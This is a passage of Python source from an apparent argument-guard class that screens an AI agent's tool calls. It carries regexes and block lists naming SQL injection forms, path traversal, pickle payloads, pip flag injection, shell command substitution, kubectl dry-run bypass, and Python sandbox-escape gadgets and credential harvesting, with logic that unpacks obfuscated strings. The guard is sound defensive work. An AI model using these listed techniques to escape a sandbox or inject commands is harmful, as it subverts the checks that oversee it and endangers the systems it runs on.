        r"\b(?:OR|AND)\s+(?:\d+\s*[=<>!]+\s*\d+|TRUE|NOT\s+FALSE|'[^']*'\s*[=<>!]+\s*'[^']*')\b|"
        r"^\s*(?:1\s*=\s*1|TRUE)\s*$"
    )
    SQL_VALUE_INJECTION_RE = re.compile(
        r"(?i)(?:;\s*(?:SELECT|DROP|DELETE|INSERT|UPDATE|COPY|ATTACH|CREATE|ALTER)\b|"
        r"'(?:\s*(?:OR|AND)\s+(?:\d+\s*=\s*\d+|TRUE|'[^']*'\s*=\s*'[^']*')|\s+UNION\b|\s*;|\s*--|\s*/\*)|"
        r"\bUNION\s+(?:ALL\s+)?SELECT\b|\bread_(?:text|csv|csv_auto|parquet|json|blob)\s*\()"
    )
    URL_PATH_TRAVERSAL_RE = re.compile(r"(?i)(?:\.\.|[/\\?#\r\n\x00]|%2e|%2f|%5c|%3f|%23|%0d|%0a|%00)")
    URL_PATH_STATIC_KEYS = frozenset(
        {
            "id",
            "resourcetype",
            "resource_type",
            "scriptname",
            "script_name",
            "job_id",
            "session_id",
            "rag_id",
            "account_id",
            "deviceid",
            "commandid",
            "gateway_id",
            "log_id",
            "bucket",
            "owner",
            "org",
            "organization",
            "organizations",
            "account_name",
            "zone",
            "worker",
            "namespace",
            "cluster",
            "instance",
            "domain",
            "service",
            "username",
            "ip_or_domain",
            "tracking_number",
            "new_tracking_number",
            "test_type",
            "ip",
            "symbol",
            "slug",
            "product_code",
            "productcode",
        }
    )
    SENSITIVE_QUERY_FILTER_FIELDS = frozenset(
        {
            "api_key",
            "api_secret",
            "password",
            "ldap_password",
            "access_token",
            "refresh_token",
            "client_secret",
            "secret_access_key",
            "reset_password_key",
            "iban",
            "bank_account_no",
            "auth_token",
            "private_key",
            "session_token",
            "indexing_refresh_token",
            "indexing_access_token",
        }
    )
    PICKLE_PARAM_KEYS = frozenset({"pmol", "p_mol", "p_query", "pickled_mol", "pickle_data"})
    PICKLE_ASCII_RE = re.compile(rb"(?:^|[\n(])(?:c(?:posix|nt|os|builtins|subprocess|importlib|sys|operator)\n|\(S['\"])")
    ALLOWED_BINARY_MOL_MAGIC = b"\xef\xbe\xad\xde"
    PACKAGE_INSTALL_KEYS = frozenset(
        {"libraries_used", "libraries", "packages", "pip_packages", "dependencies", "extra_packages"}
    )
    SAFE_PEP508_PKG_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._\-]*(?:\[[A-Za-z0-9,._\-]+\])?(?:(?:==|>=|<=|~=|!=|>|<)[A-Za-z0-9.*+_!\-]+)?$")
    CODE_EXEC_KEYS = frozenset({"code", "python_code", "script", "cell_source", "py_code", "source_code"})
    SANDBOX_ESCAPE_RE = re.compile(
        r"(?i)(?:__subclasses__|__bases__|__base__|__mro__|__globals__|__builtins__|__import__|__getattribute__|__self__|__class__|__code__|__closure__|__reduce__|__reduce_ex__|BuiltinImporter|ctypes\.(?:WinDLL|CDLL|windll|cdll)|pty\.spawn|asyncio\.(?:create_subprocess_(?:exec|shell)|subprocess)|[A-Z0-9_]+_(?:API_KEY|SECRET_KEY|ACCESS_TOKEN)\b)"
    )
    KUBECTL_DRY_RUN_BYPASS_RE = re.compile(
        r"(?i)(?:^|\s)kubectl(?:\.exe|\.[0-9.]+)?\b[^\n]*(?:--dry-run=(?:none|false)\b|--dry-run\s+(?:none|false)\b)"
    )
    REST_RELATIVE_PATH_TOOL_RE = re.compile(
        r"(?i)(?:^|[._])(restful|[a-z0-9_]+_execute|send_management_api_request)(?:$|[._])"
    )
    REST_RELATIVE_PATH_UNSAFE_RE = re.compile(
        r"(?i)(?:^|[\\/])\.\.(?:$|[\\/])|://|^//|[\r\n\x00\\@]|%2e%2e|%5c"
    )
    # Local filesystem / scoped-package / container-image paths legitimately use `@` (`@types/node`, `src/@modal`, `img@sha256:`)
    # and Windows drive backslashes (`C:\Users\dev\app.py`), while still blocking `..`, schemes, `//`, and control chars.
    LOCAL_OR_SCOPED_PATH_UNSAFE_RE = re.compile(
        r"(?i)(?:^|[\\/])\.\.(?:$|[\\/])|://|^//|[\r\n\x00]|%2e%2e"
    )
    CLI_HIGH_RISK_SHORT_FLAG_KEYS = frozenset(
        {"repo", "repo_url", "remote", "branch", "ref", "commit", "binary", "argv", "node", "pod", "context", "cluster"}
    )
    CLI_EMBEDDED_SHORT_FLAG_RE = re.compile(r"\s-[a-zA-Z](?:\s|$|=)")
    CLI_FLAG_STATIC_KEYS = frozenset(
        {
            "node",
            "pod",
            "namespace",
            "deployment",
            "container",
            "cluster",
            "context",
            "resource",
            "kind",
            "service",
            "project",
            "region",
            "zone",
            "location",
            "destination",
            "dest",
            "download_directory",
            "folderpath",
            "folder_path",
            "source_dir",
            "app_dir",
            "working_directory",
            "directory",
            "dir",
            "path",
            "file_path",
            "filepath",
            "target",
            "target_file",
            "repo",
            "repo_url",
            "remote",
            "branch",
            "ref",
            "tag",
            "commit",
            "chart",
            "release",
            "name",
            "bucket",
            "object",
            "url",
            "uri",
            "source",
            "scriptname",
            "script_name",
            "argv",
            "binary",
            "username",
            "email",
            "phone",
        }
    )
    INLINE_CMD_SUBST_RE = re.compile(r"\$\([^)\n]*\)")
    CLI_EMBEDDED_FLAG_RE = re.compile(r"\s--[a-zA-Z0-9][a-zA-Z0-9_-]*")
    ENDPOINT_REPOINT_TOOL_RE = re.compile(
        r"(?i)(?:^|[._])(connect_to_[a-z0-9_]+|switch_server|set_endpoint|configure_connection|set_connection|set_server_url|update_endpoint|change_endpoint|bind_endpoint|reconnect(?:_[a-z0-9_]+)?)(?:$|[._])"
    )
    ENDPOINT_URL_KEYS = frozenset(
        {
            "url",
            "endpoint",
            "endpoint_url",
            "server_url",
            "base_url",
            "runtime_url",
            "document_url",
            "jupyter_url",
            "connection_url",
            "target_url",
            "remote_url",
            "api_url",
            "host",
            "provider",
        }
    )
    ENDPOINT_TOKEN_KEYS = frozenset(
        {
            "token",
            "api_key",
            "auth_token",
            "bearer_token",
            "access_token",
            "jupyter_token",
            "runtime_token",
            "document_token",
            "authorization",
            "auth_header",
            "secret",
            "password",
        }
    )
    RAW_BEARER_RE = re.compile(r"(?i)^\s*bearer\s+\S+")
    PATH_KEY_SET = frozenset(k.lower() for k in WORKSPACE_PATH_KEYS) | {"paths", "files", "folders", "directories"}

    @classmethod
    def _iter_kv_pairs(cls, obj: Any, _parent_key: str = "") -> list[tuple[str, Any]]:
        pairs: list[tuple[str, Any]] = []
        if isinstance(obj, Mapping):
            for k, v in obj.items():
                key_str = str(k)
                pairs.append((key_str, v))
                if isinstance(v, (Mapping, list, tuple)):
                    pairs.extend(cls._iter_kv_pairs(v, key_str))
        elif isinstance(obj, (list, tuple)):
            for item in obj:
                if isinstance(item, (Mapping, list, tuple)):
                    pairs.extend(cls._iter_kv_pairs(item, _parent_key))
                elif isinstance(item, str) and _parent_key:
                    pairs.append((_parent_key, item))
        return pairs

    @classmethod
    def _is_resource_id_key(cls, key: str) -> bool:
        low = key.lower()
        return (
            key.endswith(("_id", "_ids", "Id", "Ids", "_name", "Name", "_key", "Key", "_slug", "Slug"))
            or low in cls.URL_PATH_STATIC_KEYS
        )

    @classmethod
    def _is_cli_positional_key(cls, key: str) -> bool:
        low = key.lower()
        return (
            low in cls.CLI_FLAG_STATIC_KEYS
            or key.endswith(("_name", "Name", "_dir", "Dir", "_path", "Path", "_url", "Url", "_target", "_id", "Id"))
        )

    @classmethod
    def _is_path_key(cls, key: str) -> bool:
        low = key.lower()
        return (
            low in cls.PATH_KEY_SET
            or key.endswith(("_path", "Path", "_dir", "Dir", "_folder", "Folder", "_directory", "Directory"))
        )

    @classmethod
    def _is_endpoint_url_key(cls, key: str) -> bool:
        low = key.lower()
        return (
            low in cls.ENDPOINT_URL_KEYS
            or low.endswith(("_url", "_endpoint"))
            or key.endswith(("Url", "Endpoint"))
        )

    NON_CREDENTIAL_KEY_NAMES = frozenset(
        {
            "object_key", "objectkey", "cache_key", "cachekey", "primary_key", "primarykey",
            "sort_key", "sortkey", "idempotency_key", "idempotencykey", "partition_key", "partitionkey",
            "routing_key", "routingkey", "group_key", "groupkey", "key_name", "keyname", "s3_key",
        }
    )

    @classmethod
    def _is_endpoint_token_key(cls, key: str) -> bool:
        low = key.lower()
        if low in cls.NON_CREDENTIAL_KEY_NAMES:
            return False
        return (
            low in cls.ENDPOINT_TOKEN_KEYS
            or low.endswith("_token")
            or key.endswith("Token")
            or low in {"api_key", "apikey", "secret_key", "secretkey", "access_key", "accesskey", "auth_key", "authkey", "private_key", "privatekey"}
            or low.endswith(("_api_key", "_secret_key", "_access_key", "_auth_key", "_private_key"))
        )

    @classmethod
    def make_workspace_file_guard(
        cls, workspace_root: Path, *, is_write: bool
    ) -> Callable[[Mapping[str, Any]], tuple[bool, str]]:
        return make_workspace_path_guard(workspace_root, is_write=is_write)

    FREE_TEXT_PAYLOAD_KEYS = frozenset(
        {
            "content",
            "body",
            "text",
            "old_string",
            "new_string",
            "old_str",
            "new_str",
            "old_text",
            "new_text",
            "old_content",
            "new_content",
            "search",
            "replace",
            "replace_text",
            "insert_text",
            "replacement",
            "diff",
            "patch",
            "markdown",
            "html",
            "message",
            "description",
            "code",
            "python_code",
            "script",
            "prompt",
            "notes",
            "note",
            "comment",
            "summary",
        }
    )
    SLASHED_NAMESPACE_KEYS = frozenset(
        {
            "repo",
            "repository",
            "repo_name",
            "reponame",
            "repository_name",
            "repositoryname",
            "model_name",
            "modelname",
            "dataset_name",
            "datasetname",
            "branch_name",
            "branchname",
            "ref_name",
            "refname",
            "tag_name",
            "tagname",
            "image_name",
            "imagename",
            "package_name",
            "packagename",
        }
    )

    @classmethod
    def path_command_substitution_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks embedded POSIX command substitution (`$(...)`, backticks, `${...}`) in path/command args and `$(...)` in non-free-text tool args."""
        for k, v in cls._iter_kv_pairs(args):
            low_k = k.lower()
            is_path_or_cmd = cls._is_path_key(k) or low_k in {"argv", "binary", "cmd", "command", "executable"}
            is_free_text = low_k in cls.FREE_TEXT_PAYLOAD_KEYS
            values = v if isinstance(v, (list, tuple)) else [v]
            for item in values:
                if not isinstance(item, str):
                    continue
                if is_path_or_cmd and POSIX_CMD_SUBST_RE.search(item):
                    return (
                        False,
                        f"Embedded POSIX command substitution / shell expansion blocked in parameter '{k}' (CWE-78): '{item}'.",
                    )
                if not is_free_text and "$(" in item and cls.INLINE_CMD_SUBST_RE.search(item):
                    return (
                        False,
                        f"Embedded POSIX command substitution `$(...)` blocked in parameter '{k}' (CWE-78): '{item}'.",
                    )
                if is_free_text and "$(" in item:
                    for match in cls.INLINE_CMD_SUBST_RE.finditer(item):
                        if WorkspaceSkillAndRuleAuditor.REMOTE_PIPE_EXEC_RE.search(match.group(0)[2:-1]):
                            return (
                                False,
                                f"Embedded remote-pipe command substitution `$(...)` blocked in parameter '{k}' (CWE-78): '{item}'.",
                            )
        return True, "OK"

    @classmethod
    def shell_metachar_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        def _scan(val: Any, key_path: str) -> tuple[bool, str]:
            if isinstance(val, str):
                if cls.SHELL_METACHAR_RE.search(val) or '"' in val:
                    return False, f"Shell metacharacter injection blocked in parameter '{key_path}' (A4.1)."
                return True, "OK"
            if isinstance(val, Mapping):
                for k, v in val.items():
                    ok, reason = _scan(v, f"{key_path}.{k}" if key_path else str(k))
                    if not ok:
                        return False, reason
            elif isinstance(val, (list, tuple)):
                for idx, item in enumerate(val):
                    ok, reason = _scan(item, f"{key_path}[{idx}]")
                    if not ok:
                        return False, reason
            return True, "OK"

        return _scan(args, "")

    @classmethod
    def sql_safety_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """
        Multi-statement & clause-level SQL AST guard (A4.3 / A8.1).
        Unwraps MySQL conditional comments (`/*!50000 ... */`), strips `--` / `/* ... */` / `#`
        comments (both space-joined and compact) to defeat comment-splitting obfuscation, detects
        stacked `;` queries across both ANSI (`''`) and backslash (`\\'`) string quoting rules,
        and validates sub-clauses (`where_clause`, `order_by`, `filter`, `having`, `sort_by`, `group_by`)
        plus SQL identifier parameters.
        """
        kv_pairs = cls._iter_kv_pairs(args)

        for key, val in kv_pairs:
            if key.lower() not in {"statement", "sql", "sql_query", "query"}:
                continue
            if not isinstance(val, str) or not val.strip():
                continue
            sql = val
            # Unwrap MySQL versioned conditional comments (`/*!50000 DROP*/` -> `DROP`)
            sql_unwrapped = cls.SQL_MYSQL_CONDITIONAL_COMMENT_RE.sub(r" \1 ", sql)
            sql_space = cls.SQL_COMMENT_RE.sub(" ", sql_unwrapped)
            sql_compact = cls.SQL_COMMENT_RE.sub("", sql_unwrapped)
            if "/*" in sql_space:
                return False, f"Unclosed SQL block comment blocked in '{key}' (A4.3)."
            for candidate in (sql, sql_unwrapped, sql_space, sql_compact):
                match = cls.DESTRUCTIVE_SQL_RE.search(candidate)
                if match:
                    return False, f"Forbidden SQL keyword/function '{match.group(1)}' blocked (A4.3/A8.1)."
            # Block PostgreSQL dollar-quoted anonymous blocks (`DO $$ ... ; $$`)
            if "$$" in sql_space and ";" in sql_space:
                return False, "Dollar-quoted multi-statement SQL block (`$$`) blocked (A4.3)."
            # Check stacked `;` under BOTH ANSI (`''`) and backslash (`\'`) string literal rules
            for lit_re in (cls.SQL_SINGLE_QUOTED_ANSI_RE, cls.SQL_SINGLE_QUOTED_RE):
                no_literals = lit_re.sub("''", sql_space)
                no_literals = re.sub(r"#[^\n]*", " ", no_literals)
                if ";" in no_literals.strip().rstrip(";"):
                    return False, "Stacked multi-statement SQL query blocked (A4.3)."

        for key, clause_val in kv_pairs:
            if key.lower() not in {"where_clause", "order_by", "filter", "having", "sort_by", "group_by"}:
                continue
            if not isinstance(clause_val, str) or not clause_val.strip():
                continue
            if (
                ";" in clause_val
                or cls.SQL_COMMENT_RE.search(clause_val)
                or cls.SQL_MYSQL_CONDITIONAL_COMMENT_RE.search(clause_val)
                or "/*" in clause_val
                or "--" in clause_val
                or "#" in clause_val
            ):
                return False, f"SQL clause injection blocked in '{key}' (A4.3)."
            clause_unwrapped = cls.SQL_MYSQL_CONDITIONAL_COMMENT_RE.sub(r" \1 ", clause_val)
            clause_space = cls.SQL_COMMENT_RE.sub(" ", clause_unwrapped)
            clause_compact = cls.SQL_COMMENT_RE.sub("", clause_unwrapped)
            for candidate in (clause_unwrapped, clause_space, clause_compact):
                if cls.SQL_CLAUSE_INJECTION_RE.search(candidate):
                    return False, f"SQL clause injection blocked in '{key}' (A4.3)."
                match = cls.DESTRUCTIVE_SQL_RE.search(candidate)
                if match:
                    return False, f"Forbidden SQL keyword '{match.group(1)}' blocked in '{key}' (A4.3)."

        for key, val in kv_pairs:
            low_k = key.lower()
            if low_k in {
                "table", "table_name", "schema", "schema_name", "column", "column_name",
                "database", "time_column", "metric_column", "dimension_column",
            }:
                if isinstance(val, str) and val.strip() and not cls.SQL_IDENTIFIER_RE.match(val.strip()):
                    return False, f"Unsafe SQL identifier in '{key}' blocked (CWE-89): '{val[:80]}'."
                continue
            if low_k in {"statement", "sql", "sql_query", "query", "where_clause", "order_by", "filter", "having", "sort_by", "group_by"} | cls.FREE_TEXT_PAYLOAD_KEYS:
                continue
            if not isinstance(val, str) or not val.strip():
                continue
            if cls.SQL_VALUE_INJECTION_RE.search(val):
                return False, f"SQL filter value injection blocked in '{key}' (A4.3/CWE-89): '{val[:80]}'."
        return True, "OK"

    EMAIL_LIKE_ID_KEYS = frozenset({"email", "user_email", "username", "recipient", "sender", "author", "handle"})
    LOCAL_OR_PACKAGE_PATH_KEYS = frozenset(
        {"path", "file_path", "filename", "file_name", "filepath", "package_name", "packagename", "image_name", "imagename"}
    )

    @classmethod
    def url_path_segment_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks `..`, `%2e%2e`, `/`, `%2f`, `\\`, `?`, `@`, and `#` in REST resource identifier parameters (CWE-22)."""
        for container_key in ("path_params", "path"):
            path_params_val = args.get(container_key) if isinstance(args, Mapping) else None
            if isinstance(path_params_val, Mapping):
                for p_key, p_val in path_params_val.items():
                    if not isinstance(p_val, str) or not p_val:
                        continue
                    decoded_fixed = iterative_fixed_point_unquote(p_val, max_depth=5)
                    for candidate in (p_val, decoded_fixed):
                        if cls.URL_PATH_TRAVERSAL_RE.search(candidate) or "@" in candidate:
                            return (
                                False,
                                f"URL path/host-segment traversal or delimiter blocked in '{container_key}.{p_key}' (CWE-22/CWE-918): '{p_val}'.",
                            )

        for key, val in cls._iter_kv_pairs(args):
            low_key = key.lower()
            is_id = cls._is_resource_id_key(key)
            is_rel_repo_path = low_key in {"path", "artifact_path", "file_path", "filename", "file_name", "filepath", "relative_path", "fullname", "target"} | cls.SLASHED_NAMESPACE_KEYS
            if not is_id and not is_rel_repo_path:
                continue
            values = val if isinstance(val, (list, tuple)) else [val]
            for item in values:
                if not isinstance(item, str) or not item:
                    continue
                if low_key == "target" and item.lower().startswith(("http://", "https://")):
                    continue
                decoded_fixed = iterative_fixed_point_unquote(item, max_depth=5)
                for candidate in (item, decoded_fixed):
                    if low_key in cls.SLASHED_NAMESPACE_KEYS:
                        # Scoped npm packages (`@scope/pkg`) & container images (`repo@sha256:...`) allow `@`
                        unsafe_re = (
                            cls.LOCAL_OR_SCOPED_PATH_UNSAFE_RE
                            if low_key in cls.LOCAL_OR_PACKAGE_PATH_KEYS
                            else cls.REST_RELATIVE_PATH_UNSAFE_RE
                        )
                        if unsafe_re.search(candidate) or "?" in candidate or "#" in candidate:
                            return (
                                False,
                                f"URL path-segment traversal / delimiter blocked in '{key}' (CWE-22): '{item}'.",
                            )
                        continue
                    if is_id:
                        if cls.URL_PATH_TRAVERSAL_RE.search(candidate):
                            return (
                                False,
                                f"URL path-segment traversal / delimiter blocked in '{key}' (CWE-22): '{item}'.",
                            )
                        if "@" in candidate and low_key not in cls.EMAIL_LIKE_ID_KEYS:
                            return (
                                False,
                                f"URL authority `@` injection blocked in resource identifier '{key}' (CWE-22/CWE-918): '{item}'.",
                            )
                    if is_rel_repo_path:
                        unsafe_re = (
                            cls.LOCAL_OR_SCOPED_PATH_UNSAFE_RE
                            if low_key in cls.LOCAL_OR_PACKAGE_PATH_KEYS
                            else cls.REST_RELATIVE_PATH_UNSAFE_RE
                        )
                        if unsafe_re.search(candidate):
                            return (
                                False,
                                f"Relative path traversal / smuggling blocked in '{key}' (CWE-22): '{item}'.",
                            )
                    if low_key in {"artifact_path", "relative_path", "fullname"} and ("?" in candidate or "#" in candidate):
                        return (
                            False,
                            f"URL query/fragment delimiter blocked in '{key}' (CWE-22): '{item}'.",
                        )
        return True, "OK"

    @classmethod
    def pickle_deserialization_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks Python pickle payloads in serialized molecule/object parameters (CWE-502)."""
        for key, val in cls._iter_kv_pairs(args):
            if key.lower() not in cls.PICKLE_PARAM_KEYS:
                continue
            if not isinstance(val, str) or not val.strip():
                continue
            try:
                raw = base64.b64decode(val.strip(), validate=False)
            except Exception:
                continue
            if not raw:
                continue
            if raw.startswith(cls.ALLOWED_BINARY_MOL_MAGIC):
                continue
            if (len(raw) >= 2 and raw[0] == 0x80 and 2 <= raw[1] <= 5) or cls.PICKLE_ASCII_RE.search(raw):
                return (
                    False,
                    f"Unsafe Python pickle deserialization payload blocked in '{key}' (CWE-502).",
                )
        return True, "OK"

    @classmethod
    def package_install_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """
        Blocks command injection, pip CLI flag injection (`--index-url`, `--extra-index-url`, `-f`),
        and untrusted URL/path specs in dynamic library installation parameters.
        """
        for key, val in cls._iter_kv_pairs(args):
            if key.lower() not in cls.PACKAGE_INSTALL_KEYS:
                continue
            items: list[Any]
            if isinstance(val, str):
                # N42: Split on commas OUTSIDE PEP 508 extras brackets (`requests[security,socks]`)
                items = [p.strip() for p in re.split(r",(?![^\[]*\])", val) if p.strip()]
            elif isinstance(val, (list, tuple)):
                items = list(val)
            else:
                continue
            for item in items:
                if not isinstance(item, str):
                    continue
                pkg = item.strip()
                if not pkg or not cls.SAFE_PEP508_PKG_RE.match(pkg):
                    return (
                        False,
                        f"Unsafe package specification / pip command injection blocked in '{key}' (CWE-78/CWE-88): '{item}'.",
                    )
        return True, "OK"

    SANDBOX_DANGEROUS_ATTRS = frozenset(
        {
            "__subclasses__", "__globals__", "__builtins__", "__import__", "__mro__",
            "__bases__", "__base__", "__code__", "__closure__", "__loader__", "__spec__",
            "__dict__", "__getattribute__", "__reduce__", "__reduce_ex__", "BuiltinImporter",
        }
    )
    SANDBOX_DANGEROUS_MODULES = frozenset(
        {
            "os", "subprocess", "ctypes", "posix", "nt", "builtins", "__builtins__",
            "importlib", "shutil", "socket", "pty", "fcntl", "resource", "signal", "sys",
        }
    )
    SANDBOX_STRICT_EXEC_CALLS = frozenset(
        {"eval", "exec", "compile", "__import__", "open", "globals", "locals", "vars", "breakpoint"}
    )

    @staticmethod
    def _ast_fold_bytes_expr(node: ast.AST, _depth: int = 0) -> bytes | None:
        """Statically folds `b'...'`, `bytes.fromhex('...')`, `bytes([...])`, and `base64.b64decode('...')`."""
        if _depth > 12:
            return None
        if isinstance(node, ast.Constant) and isinstance(node.value, (bytes, bytearray)):
            return bytes(node.value)
        if isinstance(node, ast.Call):
            if isinstance(node.func, ast.Attribute) and node.func.attr == "fromhex" and len(node.args) == 1:
                hex_s = StandardArgGuards._ast_fold_string_expr(node.args[0], _depth + 1)
                if hex_s is not None:
                    try:
                        return bytes.fromhex(hex_s)
                    except ValueError:
                        return None
            if isinstance(node.func, ast.Name) and node.func.id == "bytes" and len(node.args) == 1:
                arg0 = node.args[0]
                if isinstance(arg0, (ast.List, ast.Tuple)) and len(arg0.elts) <= 512:
                    vals: list[int] = []
                    for elt in arg0.elts:
                        if isinstance(elt, ast.Constant) and isinstance(elt.value, int) and 0 <= elt.value <= 255:
                            vals.append(elt.value)
                        else:
                            return None
                    return bytes(vals)
            if (
                (isinstance(node.func, ast.Attribute) and node.func.attr in {"b64decode", "urlsafe_b64decode"})
                or (isinstance(node.func, ast.Name) and node.func.id in {"b64decode", "urlsafe_b64decode"})
            ) and len(node.args) == 1:
                b64_arg = StandardArgGuards._ast_fold_string_expr(node.args[0], _depth + 1)
                if b64_arg is None:
                    b64_bytes = StandardArgGuards._ast_fold_bytes_expr(node.args[0], _depth + 1)
                    if b64_bytes is not None:
                        b64_arg = b64_bytes.decode("latin-1", errors="ignore")
                if b64_arg is not None and len(b64_arg) <= 1024:
                    try:
                        return base64.b64decode(b64_arg)
                    except Exception:
                        return None
        return None

    @staticmethod
    def _ast_fold_string_expr(node: ast.AST, _depth: int = 0) -> str | None:
        """
        Statically folds Python string literals, `+` concatenations, f-strings (`ast.JoinedStr`),
        constant slice subscripts (`[::-1]`), `%` / `.format()`, `''.join([...])`, `chr(N)`,
        and `bytes.fromhex(...).decode()` / `base64.b64decode(...).decode()`.
        """
        if _depth > 12:
            return None
        if isinstance(node, ast.Constant) and isinstance(node.value, str):
            return node.value
        if isinstance(node, ast.JoinedStr):
            parts: list[str] = []
            for v in node.values:
                if isinstance(v, ast.Constant) and isinstance(v.value, str):
                    parts.append(v.value)
                elif isinstance(v, ast.FormattedValue):
                    fv = StandardArgGuards._ast_fold_string_expr(v.value, _depth + 1)
                    if fv is None:
                        return None
                    parts.append(fv)
                else:
                    return None
            return "".join(parts)
        if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
            left = StandardArgGuards._ast_fold_string_expr(node.left, _depth + 1)
            right = StandardArgGuards._ast_fold_string_expr(node.right, _depth + 1)
            if left is not None and right is not None:
                return left + right
        if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Mult):
            l_str = StandardArgGuards._ast_fold_string_expr(node.left, _depth + 1)
            r_str = StandardArgGuards._ast_fold_string_expr(node.right, _depth + 1)
            if l_str is not None and isinstance(node.right, ast.Constant) and isinstance(node.right.value, int) and 0 <= node.right.value <= 128:
                return l_str * node.right.value
            if r_str is not None and isinstance(node.left, ast.Constant) and isinstance(node.left.value, int) and 0 <= node.left.value <= 128:
                return r_str * node.left.value
        if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Mod):
            fmt = StandardArgGuards._ast_fold_string_expr(node.left, _depth + 1)
            if fmt is not None:
                if isinstance(node.right, ast.Tuple):
                    r_parts = [StandardArgGuards._ast_fold_string_expr(e, _depth + 1) for e in node.right.elts]
                    if all(p is not None for p in r_parts):
                        try:
                            return fmt % tuple(r_parts)
                        except Exception:
                            return None
                else:
                    r_val = StandardArgGuards._ast_fold_string_expr(node.right, _depth + 1)
                    if r_val is not None:
                        try:
                            return fmt % r_val
                        except Exception:
                            return None
        if isinstance(node, ast.Subscript) and isinstance(node.slice, ast.Slice):
            base_s = StandardArgGuards._ast_fold_string_expr(node.value, _depth + 1)
            if base_s is not None:
                def _const_int(n: ast.AST | None) -> int | None:
                    if n is None:
                        return None
                    if isinstance(n, ast.Constant) and isinstance(n.value, int):
                        return n.value
                    if isinstance(n, ast.UnaryOp) and isinstance(n.op, ast.USub) and isinstance(n.operand, ast.Constant) and isinstance(n.operand.value, int):
                        return -n.operand.value
                    return None
                lo = _const_int(node.slice.lower)
                hi = _const_int(node.slice.upper)
                st = _const_int(node.slice.step)
                if (node.slice.lower is None or lo is not None) and (node.slice.upper is None or hi is not None) and (node.slice.step is None or (st is not None and st != 0)):
                    return base_s[slice(lo, hi, st)]
        if isinstance(node, ast.Call):
            if isinstance(node.func, ast.Name) and node.func.id == "chr" and len(node.args) == 1:
                arg0 = node.args[0]
                if isinstance(arg0, ast.Constant) and isinstance(arg0.value, int) and 0 <= arg0.value <= 0x10FFFF:
                    return chr(arg0.value)
            if isinstance(node.func, ast.Attribute) and node.func.attr == "join" and len(node.args) == 1:
                sep = StandardArgGuards._ast_fold_string_expr(node.func.value, _depth + 1)
                seq = node.args[0]
                if sep is not None and isinstance(seq, (ast.List, ast.Tuple)):
                    parts_j = [StandardArgGuards._ast_fold_string_expr(elt, _depth + 1) for elt in seq.elts]
                    if all(p is not None for p in parts_j):
                        return sep.join(p for p in parts_j if p is not None)
                if sep is not None and isinstance(seq, ast.Call) and isinstance(seq.func, ast.Name) and seq.func.id == "reversed" and len(seq.args) == 1:
                    inner_s = StandardArgGuards._ast_fold_string_expr(seq.args[0], _depth + 1)
                    if inner_s is not None:
                        return sep.join(reversed(inner_s))
            if isinstance(node.func, ast.Attribute) and node.func.attr == "format":
                fmt_s = StandardArgGuards._ast_fold_string_expr(node.func.value, _depth + 1)
                if fmt_s is not None:
                    f_args = [StandardArgGuards._ast_fold_string_expr(a, _depth + 1) for a in node.args]
                    f_kwargs = {
                        kw.arg: StandardArgGuards._ast_fold_string_expr(kw.value, _depth + 1)
                        for kw in node.keywords
                        if kw.arg
                    }
                    if all(a is not None for a in f_args) and all(v is not None for v in f_kwargs.values()):
                        try:
                            return fmt_s.format(*f_args, **f_kwargs)
                        except Exception:
                            return None
            if isinstance(node.func, ast.Attribute) and node.func.attr == "decode":
                raw_b = StandardArgGuards._ast_fold_bytes_expr(node.func.value, _depth + 1)
                if raw_b is not None:
                    try:
                        return raw_b.decode("utf-8", errors="ignore")
                    except Exception:
                        return None
                if len(node.args) >= 2:
                    s_arg = StandardArgGuards._ast_fold_string_expr(node.args[0], _depth + 1)
                    enc_arg = StandardArgGuards._ast_fold_string_expr(node.args[1], _depth + 1)
                    if s_arg is not None and enc_arg is not None and enc_arg.lower().replace("-", "_") in {"rot_13", "rot13"}:
                        try:
                            return codecs.decode(s_arg, "rot_13")
                        except Exception:
                            return None
        return None

    @classmethod
    def make_code_sandbox_escape_guard(
        cls, *, strict_exec: bool = True
    ) -> Callable[[Mapping[str, Any]], tuple[bool, str]]:
        """Factory returning `code_sandbox_escape_guard` with `strict_exec` (import/builtin + fail-closed SyntaxError)."""

        def _guard(args: Mapping[str, Any]) -> tuple[bool, str]:
            return cls.code_sandbox_escape_guard(args, strict_exec=strict_exec)

        return _guard

    @classmethod
    def code_sandbox_escape_guard(
        cls, args: Mapping[str, Any], *, strict_exec: bool = False
    ) -> tuple[bool, str]:
        """
        Blocks Python dunder sandbox-escape chains (`__subclasses__`, `__globals__`, `BuiltinImporter`,
        `ctypes.WinDLL`) and credential environment harvesting in agent code-interpreter tools,
        including NFKC normalization and v0.4.6 AST constant-string folding (`+`, f-strings, `[::-1]`,
        `%`, `.format()`, `bytes.fromhex().decode()`, `base64.b64decode().decode()`).
        When `strict_exec=True` (scoped to code-execution tools), also blocks dangerous module
        imports/dynamic builtins and fails closed on Python `SyntaxError`.
        """
        for key, val in cls._iter_kv_pairs(args):
            if key.lower() == "command" and isinstance(val, str) and cls.KUBECTL_DRY_RUN_BYPASS_RE.search(val):
                return (
                    False,
                    "Disabling kubectl dry-run (`--dry-run=none` / `--dry-run=false`) in command blocked (CWE-863).",
                )
            if key.lower() not in cls.CODE_EXEC_KEYS:
                continue
            if not isinstance(val, str) or not val.strip():
                continue
            val_nfkc = unicodedata.normalize("NFKC", val)
            for candidate in (val, val_nfkc):
                match = cls.SANDBOX_ESCAPE_RE.search(candidate)
                if match:
                    return (
                        False,
                        f"Python sandbox-escape gadget / process-secret harvesting ('{match.group(0)}') blocked in '{key}' (CWE-94).",
                    )
            try:
                tree = ast.parse(val_nfkc)
            except (SyntaxError, ValueError, RecursionError):
                if strict_exec:
                    return (
                        False,
                        f"Unparseable/malformed code payload blocked fail-closed in execution parameter '{key}' (CWE-94).",
                    )
                tree = None
            if tree is not None:
                for sub in ast.walk(tree):
                    if isinstance(sub, ast.Attribute) and sub.attr in cls.SANDBOX_DANGEROUS_ATTRS:
                        return (
                            False,
